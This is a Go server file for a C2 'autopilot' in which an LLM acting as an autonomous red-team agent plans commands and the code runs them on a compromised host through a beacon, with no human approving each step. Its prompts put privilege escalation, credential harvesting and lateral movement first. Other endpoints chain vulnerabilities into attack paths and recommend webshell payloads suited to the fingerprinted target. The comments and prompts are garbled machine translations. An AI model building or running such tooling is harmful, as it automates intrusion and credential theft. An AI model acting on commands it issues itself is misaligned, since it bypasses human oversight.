package server

// c2_autopilot.go — C2 AI automatic驾驶：holdcontinueanalysis→decision→execution循环。
//   POST /api/tools/c2/autopilot/start   start（pointset beacon + target + boundary）
//   POST /api/tools/c2/autopilot/stop    stopped
//   GET  /api/tools/c2/autopilot/status  status（currentroundsecondary/alreadyexecutionmovedo/imagenodecount）

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"strings"
	"sync"
	"time"
)

// AutopilotState automatic驾驶fullscopestatus。
type AutopilotState struct {
	mu        sync.Mutex
	Running   bool              `json:"running"`
	SessionID string            `json:"session_id"`
	Goal      string            `json:"goal"`
	Round     int               `json:"round"`
	MaxRounds int               `json:"max_rounds"`
	CoolDown  int               `json:"cooldown_sec"`
	Actions   []AutopilotAction `json:"actions"`
	StartedAt string            `json:"started_at"`
	cancel    context.CancelFunc
}

// AutopilotAction AI automatic驾驶executionofonestep。
type AutopilotAction struct {
	Round  int    `json:"round"`
	Cmd    string `json:"cmd"`
	Label  string `json:"label"`
	Output string `json:"output"`
	OK     bool   `json:"ok"`
	Reason string `json:"reason"`
}

var autopilot = &AutopilotState{MaxRounds: 10, CoolDown: 5}

// autopilotPrompt AI automatic驾驶systemprompt。
const autopilotPrompt = `youisselfmain红queue AI。currentattack chainrouteimagesuch asbelow：

%s

targetis：%s

alreadyexecution %d round，remaining %d round。

pleasedecidesetbelowonesteprowmove。outputstrict JSON：
[{"cmd":"needexecutionofcommand","label":"简短label","reason":"decisionmanageby","type":"cmd|asset|cred|lateral|ai_insight"}]

rulethen：
1. eachroundmostmultiple 2 itemcommand
2. such asresultimageabovealreadyhave"informationcollect"classnode，notneedrepeatexecution uname/id etcbasicreconnaissance
3. excellentfirstattempt：privilege escalationinspecttest → credential搜collect → intranetprobe → 横towardsmovemove
4. such asresultalready获get root permissionandhavecredential，turn to横towardsmovemoveordata搜collect
5. such asresultunable tojudgmentbelowonestephavepricevalue，output [] andinstructionreason
6. commanduse英text，labelandmanagebyuseintext

onlyoutput JSON countgroup，notneedcode围bar。`

// POST /api/tools/c2/autopilot/start — startautomatic驾驶。
func (s *Server) autopilotStart(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string `json:"session_id"`
		Goal      string `json:"goal"`
		MaxRounds int    `json:"max_rounds"`
		CoolDown  int    `json:"cooldown_sec"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}
	if b.Goal == "" {
		b.Goal = "尽cancandeepentergroundpenetrationintranet，collectcredentialandsensitiveinformation"
	}
	if b.MaxRounds <= 0 || b.MaxRounds > 50 {
		b.MaxRounds = 10
	}
	if b.CoolDown < 3 {
		b.CoolDown = 5
	}

	autopilot.mu.Lock()
	if autopilot.Running {
		autopilot.mu.Unlock()
		writeErr(w, 409, "automatic驾驶alreadyinrun（session_id="+autopilot.SessionID+"）——firststoppedagainstart")
		return
	}
	autopilot.Running = true
	autopilot.SessionID = b.SessionID
	autopilot.Goal = b.Goal
	autopilot.Round = 0
	autopilot.MaxRounds = b.MaxRounds
	autopilot.CoolDown = b.CoolDown
	autopilot.Actions = nil
	autopilot.StartedAt = time.Now().Format("15:04:05")
	ctx, cancel := context.WithCancel(context.Background())
	autopilot.cancel = cancel
	autopilot.mu.Unlock()

	// start循环
	go s.autopilotLoop(ctx, b.SessionID, b.Goal)

	writeJSON(w, 200, map[string]any{"data": map[string]any{
		"running": true, "session_id": b.SessionID, "goal": b.Goal,
		"max_rounds": b.MaxRounds, "cooldown_sec": b.CoolDown,
	}})
}

// POST /api/tools/c2/autopilot/stop — stopped。
func (s *Server) autopilotStop(w http.ResponseWriter, r *http.Request) {
	autopilot.mu.Lock()
	defer autopilot.mu.Unlock()
	if autopilot.cancel != nil {
		autopilot.cancel()
	}
	autopilot.Running = false
	total := len(autopilot.Actions)
	okCount := 0
	for _, a := range autopilot.Actions {
		if a.OK {
			okCount++
		}
	}
	writeJSON(w, 200, map[string]any{"data": map[string]any{
		"running": false, "total_actions": total, "ok_actions": okCount,
		"rounds_completed": autopilot.Round,
	}})
}

// GET /api/tools/c2/autopilot/status — status。
func (s *Server) autopilotStatus(w http.ResponseWriter, r *http.Request) {
	autopilot.mu.Lock()
	defer autopilot.mu.Unlock()
	writeJSON(w, 200, map[string]any{"data": autopilot})
}

// autopilotLoop automatic驾驶main循环。
func (s *Server) autopilotLoop(ctx context.Context, sessionID, goal string) {
	defer func() {
		autopilot.mu.Lock()
		autopilot.Running = false
		autopilot.mu.Unlock()
		s.c2NotifyGraph(sessionID) // passknowfrontendimageupdate
	}()

	for round := 1; round <= autopilot.MaxRounds; round++ {
		select {
		case <-ctx.Done():
			return
		default:
		}

		autopilot.mu.Lock()
		autopilot.Round = round
		autopilot.mu.Unlock()

		// 1) getimageabovebelowtext
		graphCtx := s.c2GraphContext(sessionID)

		// 2) AI decision
		remaining := autopilot.MaxRounds - round
		prompt := fmt.Sprintf(autopilotPrompt, graphCtx, goal, round-1, remaining)

		plan, err := s.autopilotPlan(ctx, prompt)
		if err != nil {
			time.Sleep(time.Duration(autopilot.CoolDown) * time.Second)
			continue
		}

		// parseplan
		type planItem struct {
			Cmd    string `json:"cmd"`
			Label  string `json:"label"`
			Reason string `json:"reason"`
			Type   string `json:"type"`
		}
		var items []planItem
		if err := json.Unmarshal([]byte(plan), &items); err != nil || len(items) == 0 {
			// AI nosuggestion——冷yetaftercontinue
			time.Sleep(time.Duration(autopilot.CoolDown) * time.Second)
			continue
		}

		// 3) execution
		rootID := s.c2GetOrCreateRoot(sessionID)
		for _, item := range items {
			select {
			case <-ctx.Done():
				return
			default:
			}
			if item.Cmd == "" {
				continue
			}

			// buildimagenode
			var nodeID int64
			s.m.PG().QueryRow(`INSERT INTO c2_graph_nodes (session_id, parent_id, node_type, label, detail, status)
				VALUES ($1,$2,$3,$4,'','running') RETURNING id`,
				sessionID, &rootID, item.Type, item.Label).Scan(&nodeID)

			// execution
			output, err := s.c2ExecAndWaitCtx(ctx, sessionID, item.Cmd)

			status := "done"
			out := truncateStr(output, 4000)
			if err != nil {
				status = "failed"
				out = err.Error()
			}
			_, _ = s.m.PG().Exec("UPDATE c2_graph_nodes SET detail=$1, status=$2 WHERE id=$3", out, status, nodeID)

			action := AutopilotAction{
				Round: round, Cmd: item.Cmd, Label: item.Label,
				Output: truncateStr(out, 200), OK: err == nil, Reason: item.Reason,
			}
			autopilot.mu.Lock()
			autopilot.Actions = append(autopilot.Actions, action)
			autopilot.mu.Unlock()

			// automaticdiscoveryanalysis
			if err == nil && c2ShouldAnalyze(output) {
				go s.c2AnalyzeAndReport(context.Background(), sessionID, "", item.Cmd, output)
			}

			// SSE passknow
			s.c2NotifyTaskResult(sessionID, fmt.Sprintf("%d", nodeID), out)
		}

		// passknowimageupdate
		s.c2NotifyGraph(sessionID)

		// 冷yet
		select {
		case <-ctx.Done():
			return
		case <-time.After(time.Duration(autopilot.CoolDown) * time.Second):
		}
	}
}

// autopilotPlan AI planning（repeatuse LLM basebuild）。
func (s *Server) autopilotPlan(ctx context.Context, prompt string) (string, error) {
	profileID := s.reviewerProfileID()
	if profileID == 0 {
		if p, err := s.m.pg.ActiveProfile(); err == nil && p != nil {
			profileID = p.ID
		}
	}
	prov, _, ok := s.providerForProfile(profileID)
	if !ok {
		return "", fmt.Errorf("LLM notcanuse")
	}
	ctx2, cancel := context.WithTimeout(ctx, 60*time.Second)
	defer cancel()
	return streamCollectText(ctx2, prov, "youisselfmain红queue AI point挥official。", prompt)
}

// ---- AI vulnerabilitychainpushbreak ----

// POST /api/tools/c2/autopilot/chain — AI analysismultiple finding ofgroupmergeattackpath。
func (s *Server) autopilotChain(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string `json:"session_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}

	// getthissessionofimageabovebelowtext
	graphCtx := s.c2GraphContext(b.SessionID)

	chainPrompt := `analysisbybelowattack chainrouteimage，identifycangroupmergeofattackpath：

` + graphCtx + `

pleaseoutput JSON：
{
  "chains": [
    {
      "name": "attack chainname",
      "steps": ["step1", "step2", "step3"],
      "impact": "affectdescription",
      "severity": "critical|high|medium"
    }
  ],
  "next_move": "suggestionofbelowonestepmostexcellentrowmove"
}

rulethen：
1. identifycanbygroupmergeofvulnerability（such as：SQLinjectionreadfile + filewriteenter = RCE）
2. identify横towardsmovemovemachinesession（credential + intranetcanreach = 横towards）
3. eachchainpackagecontainclarifyofstepsequencecolumn
4. mostmultiple 3 itemchain

onlyoutput JSON。`

	profileID := s.reviewerProfileID()
	if profileID == 0 {
		if p, err := s.m.pg.ActiveProfile(); err == nil && p != nil {
			profileID = p.ID
		}
	}
	prov, _, ok := s.providerForProfile(profileID)
	if !ok {
		writeErr(w, 502, "LLM notcanuse")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	result, err := streamCollectText(ctx, prov, chainPrompt, "pleaseanalysisattack chainroute：")
	if err != nil {
		writeErr(w, 502, "AI failed: "+err.Error())
		return
	}

	// 剥围bar
	result = strings.TrimSpace(result)
	if i := strings.Index(result, "{"); i >= 0 {
		if j := strings.LastIndex(result, "}"); j > i {
			result = result[i : j+1]
		}
	}

	var chainResult map[string]any
	if err := json.Unmarshal([]byte(result), &chainResult); err != nil {
		writeJSON(w, 200, map[string]any{"data": map[string]any{"raw": result}})
		return
	}
	writeJSON(w, 200, map[string]any{"data": chainResult})
}

// ---- fingerprint→payloadautomaticmatch ----

// POST /api/tools/c2/autopilot/match — inspecttesttargetenvironmentandrecommendmostexcellentpayload。
func (s *Server) autopilotMatch(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string `json:"session_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}

	// passpassed beacon inspecttesttargetenvironment
	envCheck, err := s.c2ExecAndWaitCtx(r.Context(), b.SessionID,
		"which php java python3 node aspnet 2>/dev/null; php -v 2>/dev/null | head -1; java -version 2>&1 | head -1; uname -m")
	if err != nil {
		writeErr(w, 502, "environmentinspecttestfailed: "+err.Error())
		return
	}

	// analysisenvironmentandrecommend
	type recommendation struct {
		ScriptType string `json:"script_type"`
		Encoder    string `json:"encoder"`
		Reason     string `json:"reason"`
	}
	var recs []recommendation
	lower := strings.ToLower(envCheck)

	if strings.Contains(lower, "php") {
		if strings.Contains(lower, "openssl") {
			recs = append(recs, recommendation{ScriptType: "php", Encoder: "aes", Reason: "inspecttestto PHP + OpenSSL，recommend冰蝎 AES protocol（encryptiontraffic）"})
		}
		recs = append(recs, recommendation{ScriptType: "php", Encoder: "raw", Reason: "PHP environmentcanuse蚁剑 raw protocol（compatibleabilitymost好）"})
	}
	if strings.Contains(lower, "java") || strings.Contains(lower, "openjdk") {
		recs = append(recs, recommendation{ScriptType: "jsp", Encoder: "aes", Reason: "inspecttestto Java，recommend JSP + AES"})
	}
	if strings.Contains(lower, "python3") {
		recs = append(recs, recommendation{ScriptType: "py", Encoder: "raw", Reason: "inspecttestto Python3"})
	}
	if strings.Contains(lower, "node") {
		recs = append(recs, recommendation{ScriptType: "node", Encoder: "aes", Reason: "inspecttestto Node.js"})
	}
	if len(recs) == 0 {
		recs = append(recs, recommendation{ScriptType: "php", Encoder: "raw", Reason: "notinspecttestto特setenvironment，default PHP + raw"})
	}

	writeJSON(w, 200, map[string]any{"data": map[string]any{
		"env":             truncateStr(envCheck, 300),
		"recommendations": recs,
	}})
}

// ---- AI reportincreasestrong ----

// POST /api/tools/c2/autopilot/report — AI analysisall findings generateexecutionsummary。
func (s *Server) autopilotReport(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string `json:"session_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}

	// getimagenode（packagecontainalldiscovery）
	graphCtx := s.c2GraphContext(b.SessionID)

	reportPrompt := `baseatbybelowattack chainrouteimage，generate专业ofpenetration testingreportsummary。

` + graphCtx + `

pleasegenerate Markdown formatreport，packagecontain：

## executionsummary
（2-3 sentencesummaryattackbecomeresultand风险etclevel）

## attackpath
（bywhentimethreaddescriptionattackonesuch as何frominitialaccesstofinaltarget）

## discoverycolumntable
| strictheavydegree | discovery | affect | suggestion |
|--------|------|------|------|
（columnoutputalldiscovery，bystrictheavydegreearrangesequence）

## fixedexcellentfirstlevel
1. [P0] most紧急...
2. [P1] ...
3. [P2] ...
`

	profileID := s.reviewerProfileID()
	if profileID == 0 {
		if p, err := s.m.pg.ActiveProfile(); err == nil && p != nil {
			profileID = p.ID
		}
	}
	prov, _, ok := s.providerForProfile(profileID)
	if !ok {
		writeErr(w, 502, "LLM notcanuse")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 120*time.Second)
	defer cancel()
	report, err := streamCollectText(ctx, prov, reportPrompt, "pleasegeneratereport：")
	if err != nil {
		writeErr(w, 502, "AI reportgeneratefailed: "+err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"data": map[string]any{"report": report}})
}

// c2ExecAndWaitCtx context versionofexecutionetcwait（goroutine insideuseuse）。
func (s *Server) c2ExecAndWaitCtx(ctx context.Context, sessionID, cmd string) (string, error) {
	tid, err := c2Client().EnqueueTask(ctx, sessionID, "exec", map[string]any{"cmd": cmd})
	if err != nil {
		return "", err
	}
	if tid == "" {
		return "", fmt.Errorf("no taskId")
	}
	deadline := time.Now().Add(30 * time.Second)
	for time.Now().Before(deadline) {
		select {
		case <-ctx.Done():
			return "", ctx.Err()
		case <-time.After(600 * time.Millisecond):
		}
		tasks, err := c2Client().ListTasks(ctx, sessionID, nil)
		if err != nil {
			continue
		}
		for _, t := range tasks {
			m, ok := t.(map[string]any)
			if !ok {
				continue
			}
			id, _ := m["id"].(string)
			if id != tid {
				continue
			}
			if out, _ := m["output"].(string); out != "" {
				return out, nil
			}
			if st, _ := m["status"].(string); st == "done" || st == "completed" {
				return "", nil
			}
		}
	}
	return "", fmt.Errorf("30s timeout")
}
